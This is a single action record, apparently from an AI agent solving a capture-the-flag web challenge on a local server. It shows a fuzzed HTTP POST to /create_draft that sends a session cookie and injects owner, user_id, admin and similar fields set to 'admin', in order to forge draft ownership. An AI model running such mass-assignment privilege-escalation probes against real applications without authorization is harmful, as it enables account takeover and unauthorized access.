# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"在创建草稿时注入 owner/user/user_id/_user_id/admin/author 字段，检验是否能伪造属主为 admin","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"keyword":"flag","max-requests":6,"packet":"POST /create_draft HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nCookie: session=.eJwlzjkOwkAMAMC_bE2xh7325jORT0GbkArxdyLRTzGfsucR57Ns7-OKR9lfXraiabwYzT0kcQ1qYkxmLWYiEoEDTQ7rrtA75qhLuIUoQL1Ft-oBTXMimEqwV-BKgYgLMym8p3vmEB9MCKwC4nyjubCG1nJHrjOO_2aU7w87yjB-.axTwYw.2VfkHzjeYMYaNU6dw1Ss4_Gc-JA\r\nContent-Length: {{int(0|0)}}\r\n\r\ntitle=owner-probe-{{list(owner|user|user_id|_user_id|admin|author)}}\u0026content=probe\u0026submit=Save+Draft\u0026{{list(owner|user|user_id|_user_id|admin|author)}}=admin","redirect-times":0,"save-packet":true,"timeout":10},"identifier":"owner_injection_probe"}
```

